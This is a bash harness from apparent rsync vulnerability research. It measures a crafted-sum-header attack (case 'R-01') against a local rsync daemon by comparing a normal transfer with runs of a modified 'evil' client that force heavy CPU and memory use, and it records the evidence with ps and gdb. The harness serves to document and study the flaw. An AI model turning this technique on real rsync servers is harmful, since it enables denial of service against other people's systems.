#!/bin/bash
# ---------------------------------------------------------------------------
# R-01 controlled 3-case measurement (reuses prebuilt rsync-asan / rsync-evil)
#   A: normal --append-verify                         -> baseline
#   B: crafted sum header, default --max-alloc        -> backstop aborts transfer
#   C: crafted sum header + forwarded --max-alloc=0   -> sustained CPU/RSS burn
# Writes evidence to /root/vulnresearch/poc/rsync_r01/evidence.txt
# ---------------------------------------------------------------------------
set -u
R=/root/vulnresearch
W=$R/work
P=$R/poc/rsync_r01
GOOD=$W/rsync-asan/rsync
EVIL=$W/rsync-evil/rsync
EV=$P/evidence.txt
mkdir -p "$P/logs" "$P/src"
[ -f "$P/src/basis.bin" ] || dd if=/dev/urandom of="$P/src/basis.bin" bs=1K count=1024 status=none
: > "$EV"
log(){ echo "$@" | tee -a "$EV"; }
export ASAN_OPTIONS=detect_leaks=0:abort_on_error=0:halt_on_error=0
export UBSAN_OPTIONS=halt_on_error=0
echo 0 > /proc/sys/kernel/yama/ptrace_scope 2>/dev/null

run_case(){
  NAME=$1; PORT=$2; IS_EVIL=$3; MAXZERO=$4; TMO=$5
  log ""
  log "===== CASE $NAME (port=$PORT crafted=$IS_EVIL max-alloc-0=$MAXZERO) ====="
  D=$P/dest_$NAME
  mkdir -p "$D"
  head -c 524288 "$P/src/basis.bin" > "$D/basis.bin"
  CFG=$P/rsyncd_$NAME.conf
  cat > "$CFG" <<EOF
pid file = $P/rsyncd_$NAME.pid
port = $PORT
address = 127.0.0.1
use chroot = no
max connections = 4
log file = $P/logs/rsyncd_$NAME.log
[test]
  path = $D
  read only = no
  uid = root
  gid = root
EOF
  "$GOOD" --daemon --config="$CFG" --no-detach > "$P/logs/daemon_$NAME.log" 2>&1 &
  DPID=$!
  sleep 2
  BIN=$GOOD; [ "$IS_EVIL" = "1" ] && BIN=$EVIL
  EXTRA=""; [ "$MAXZERO" = "1" ] && EXTRA="--max-alloc=0"
  S=$(date +%s.%N)
  if [ "$IS_EVIL" = "1" ]; then
    timeout "$TMO" env WB_EVIL_COUNT=2147483647 "$BIN" -a --no-W --append-verify $EXTRA --port=$PORT \
        "$P/src/basis.bin" rsync://127.0.0.1/test/ > "$P/logs/client_$NAME.log" 2>&1 &
  else
    timeout "$TMO" "$BIN" -a --no-W --append-verify --port=$PORT \
        "$P/src/basis.bin" rsync://127.0.0.1/test/ > "$P/logs/client_$NAME.log" 2>&1 &
  fi
  CPID=$!
  sleep 4
  log "--- t=4s process sample (pid ppid %cpu rss time) ---"
  ps -eo pid,ppid,pcpu,rss,time,args --sort=-pcpu | grep -E "[r]sync-(asan|evil)/rsync" | head -6 >> "$EV"
  WPID=$(ps -eo pid,pcpu,args --sort=-pcpu | awk '/[r]sync-asan\/rsync/ {print $1; exit}')
  if [ "$NAME" = "C" ] && [ -n "$WPID" ] && [ "$WPID" != "$DPID" ]; then
    log "--- gdb @ t=4s (worker pid $WPID) ---"
    gdb -q -p "$WPID" -batch -ex "set pagination off" -ex "bt 6" \
        -ex "frame 3" -ex "p sum.flength" -ex "p j" -ex "p offset" >> "$EV" 2>&1
  fi
  sleep 4
  log "--- t=8s process sample ---"
  ps -eo pid,ppid,pcpu,rss,time,args --sort=-pcpu | grep -E "[r]sync-(asan|evil)/rsync" | head -6 >> "$EV"
  wait "$CPID" 2>/dev/null
  RC=$?
  E=$(date +%s.%N)
  log "CASE=$NAME CLIENT_RC=$RC ELAPSED=$(awk -v a="$S" -v b="$E" 'BEGIN{printf "%.2f",b-a}')s DEST_SIZE=$(stat -c%s "$D/basis.bin" 2>/dev/null)"
  log "--- client log ---"
  tail -8 "$P/logs/client_$NAME.log" >> "$EV"
  for p in $(pgrep -P "$DPID" 2>/dev/null); do kill -9 "$p" 2>/dev/null; done
  kill -9 "$DPID" 2>/dev/null
  pkill -9 -f "rsyncd_$NAME.conf" 2>/dev/null
  sleep 1
}

run_case A 8873 0 0 15
run_case B 8874 1 0 15
run_case C 8875 1 1 12

log ""
log "=== SUMMARY ==="
grep -E "^CASE=|^=====" "$EV"
log "=== injection markers ==="
grep -h "WB_INJECT" "$P"/logs/client_*.log 2>/dev/null
log "=== leftover rsync procs ==="
ps -eo pid,args | grep -E "[r]sync-(asan|evil)/rsync" | head -10
echo "MEASURE_DONE"
